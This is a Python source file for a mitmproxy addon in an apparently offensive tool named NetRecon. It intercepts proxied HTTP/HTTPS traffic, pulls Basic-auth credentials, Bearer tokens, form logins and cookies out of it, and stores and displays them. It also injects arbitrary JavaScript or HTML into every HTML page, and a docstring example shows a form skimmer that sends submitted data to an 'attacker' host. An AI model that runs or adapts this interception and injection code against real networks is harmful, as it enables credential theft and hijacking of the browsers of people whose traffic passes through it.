"""
NetRecon — HTTP Interceptor (mitmproxy addon)
Logs and optionally modifies HTTP/HTTPS flows captured via transparent proxy.
Credentials, tokens, POST bodies, and cookies are extracted and persisted.
"""

from __future__ import annotations

import json
import time
from pathlib import Path
from typing import Optional

from netrecon.utils.console import console


class HTTPInterceptor:  # noqa: E302 — content-injection methods added below
    """mitmproxy addon that logs every HTTP/HTTPS flow to JSON.

    This class is usable both as a standalone mitmproxy addon and as a
    pure Python event receiver (for unit testing without mitmproxy running).

    Usage (embedded mitmproxy)::

        from mitmproxy.tools.dump import DumpMaster
        from mitmproxy.options import Options

        interceptor = HTTPInterceptor(session_dir="output/sessions/mitm01")
        opts = Options(listen_host="0.0.0.0", listen_port=8080, ssl_insecure=True)
        master = DumpMaster(opts)
        master.addons.add(interceptor)
        master.run()

    Usage (direct, for testing)::

        interceptor = HTTPInterceptor()
        interceptor.process_request_data("192.168.1.5", "GET", "http://example.com/", {}, "")
    """

    def __init__(self, session_dir: str = "output/sessions/mitm"):
        self.session_dir = Path(session_dir)
        self.session_dir.mkdir(parents=True, exist_ok=True)
        self._flow_file   = self.session_dir / "http_flows.json"
        self._flows:  list[dict] = []
        self._creds:  list[dict] = []

        # Content injection (optional) — set via inject_js() / inject_html()
        self._inject_js:   Optional[str] = None
        self._inject_html: Optional[str] = None

        if self._flow_file.exists():
            try:
                self._flows = json.loads(self._flow_file.read_text())
            except Exception:
                pass

    # ── Content injection API ─────────────────────────────────────────────────

    def inject_js(self, js_code: str) -> None:
        """Set a JavaScript payload to inject into every HTML response.

        The JS is wrapped in a ``<script>`` tag and appended before ``</body>``.
        Useful for demonstrating XSS, keylogging, or BeEF hook injection.

        Args:
            js_code: Raw JavaScript (without ``<script>`` tags).

        Example::

            interceptor.inject_js("alert('NetRecon: MITM active!')")
            interceptor.inject_js(
                "document.forms[0].onsubmit = function(e) {"
                "  fetch('http://attacker/log?d=' + btoa(new FormData(document.forms[0])));"
                "}"
            )
        """
        self._inject_js = js_code
        self._inject_html = None  # exclusive

    def inject_html(self, html_fragment: str) -> None:
        """Set an HTML fragment to inject into every HTML response.

        Appended immediately before ``</body>``. Useful for injecting
        banners, fake forms, or iframes.

        Args:
            html_fragment: Raw HTML string.

        Example::

            interceptor.inject_html(
                '<div style="position:fixed;top:0;left:0;z-index:9999;'
                'background:red;color:#fff;padding:10px">'
                'NetRecon MITM Active</div>'
            )
        """
        self._inject_html = html_fragment
        self._inject_js = None  # exclusive

    def clear_injection(self) -> None:
        """Remove any active content injection payload."""
        self._inject_js = None
        self._inject_html = None

    # ── mitmproxy addon hooks ─────────────────────────────────────────────────

    def request(self, flow) -> None:
        """Called by mitmproxy for every HTTP request."""
        try:
            req = flow.request
            entry = self._build_entry(
                client_ip=flow.client_conn.peername[0] if flow.client_conn else "?",
                method=req.method,
                url=req.pretty_url,
                req_headers=dict(req.headers),
                req_body=req.get_text(strict=False) or "",
            )
            self._store(entry)
        except Exception:
            pass

    def response(self, flow) -> None:
        """Called by mitmproxy for every HTTP response — updates the flow record and injects."""
        try:
            resp = flow.response
            url  = flow.request.pretty_url
            # Find the matching flow entry by URL and update it
            for entry in reversed(self._flows):
                if entry.get("url") == url:
                    entry["response_code"] = resp.status_code
                    entry["response_body"] = (resp.get_text(strict=False) or "")[:500]
                    break
            # Content injection
            self._maybe_inject(flow)
            self._persist()
        except Exception:
            pass

    def _maybe_inject(self, flow) -> None:
        """Inject JS or HTML into HTML responses if injection is set."""
        if not (self._inject_js or self._inject_html):
            return
        try:
            resp = flow.response
            ct = resp.headers.get("content-type", "")
            if "text/html" not in ct:
                return
            body = resp.get_text(strict=False) or ""
            if self._inject_js:
                tag = f"<script>{self._inject_js}</script>"
            else:
                tag = self._inject_html or ""
            # Insert before </body> or append
            if "</body>" in body.lower():
                idx = body.lower().rfind("</body>")
                body = body[:idx] + tag + body[idx:]
            else:
                body += tag
            resp.text = body
        except Exception:
            pass

    # ── Direct Python API (no mitmproxy runtime needed) ───────────────────────

    def process_request_data(
        self,
        client_ip:   str,
        method:      str,
        url:         str,
        headers:     dict,
        body:        str,
        resp_code:   Optional[int] = None,
        resp_body:   Optional[str] = None,
    ) -> dict:
        """Process raw request data directly (useful for testing/TUI integration).

        Args:
            client_ip:  Source IP of the request.
            method:     HTTP method (GET, POST, …).
            url:        Full request URL.
            headers:    Dict of request headers.
            body:       Request body (may be empty).
            resp_code:  Optional response status code.
            resp_body:  Optional response body (truncated to 500 chars).

        Returns:
            The flow entry dict that was stored.
        """
        entry = self._build_entry(client_ip, method, url, headers, body)
        if resp_code is not None:
            entry["response_code"] = resp_code
            entry["response_body"] = (resp_body or "")[:500]
        self._store(entry)
        return entry

    # ── Query API ─────────────────────────────────────────────────────────────

    def get_flows(self) -> list[dict]:
        return list(self._flows)

    def get_credentials(self) -> list[dict]:
        return list(self._creds)

    def flow_count(self) -> int:
        return len(self._flows)

    def cred_count(self) -> int:
        return len(self._creds)

    # ── Internal ──────────────────────────────────────────────────────────────

    def _build_entry(self, client_ip, method, url, req_headers, req_body) -> dict:
        import base64, re

        entry: dict = {
            "timestamp":     time.strftime("%Y-%m-%d %H:%M:%S"),
            "client_ip":     client_ip,
            "method":        method,
            "url":           url,
            "host":          req_headers.get("host", req_headers.get("Host", "")),
            "user_agent":    req_headers.get("user-agent", req_headers.get("User-Agent", ""))[:120],
            "cookie":        req_headers.get("cookie",     req_headers.get("Cookie",     ""))[:200],
            "req_body":      req_body[:400] if req_body else "",
            "response_code": None,
            "response_body": "",
            "cred":          None,
        }

        # HTTP Basic Auth
        auth = req_headers.get("authorization", req_headers.get("Authorization", ""))
        if auth.lower().startswith("basic "):
            try:
                decoded = base64.b64decode(auth[6:]).decode("utf-8", errors="ignore")
                if ":" in decoded:
                    u, p = decoded.split(":", 1)
                    entry["cred"] = {"user": u, "pass": p, "type": "Basic"}
            except Exception:
                pass

        # Bearer / API tokens
        if auth.lower().startswith("bearer "):
            token = auth[7:].strip()
            entry["cred"] = {"user": "token", "pass": token[:80], "type": "Bearer"}

        # Form POST body credentials
        if method == "POST" and req_body:
            pairs = dict(kv.split("=", 1) for kv in req_body.split("&") if "=" in kv)
            user = pairs.get("username") or pairs.get("user") or pairs.get("email") or pairs.get("login")
            pw   = pairs.get("password") or pairs.get("pass") or pairs.get("pwd")
            if user and pw:
                from urllib.parse import unquote_plus
                entry["cred"] = {"user": unquote_plus(user), "pass": unquote_plus(pw), "type": "Form POST"}

        return entry

    def _store(self, entry: dict) -> None:
        self._flows.append(entry)
        if entry.get("cred"):
            self._creds.append({**entry["cred"], "url": entry["url"],
                                 "timestamp": entry["timestamp"],
                                 "client_ip": entry["client_ip"]})
            console.print(
                f"[bold red]  🔑 HTTP CRED[/bold red]  "
                f"[cyan]{entry['cred']['type']}[/cyan]  "
                f"[dim]{entry['client_ip']}[/dim]  "
                f"[bold]{entry['cred']['user']}[/bold]:[bold yellow]{entry['cred']['pass'][:40]}[/bold yellow]  "
                f"[dim]{entry['url'][:60]}[/dim]"
            )
        self._persist()

    def _persist(self) -> None:
        try:
            self._flow_file.write_text(json.dumps(self._flows[-500:], indent=2))
        except Exception:
            pass
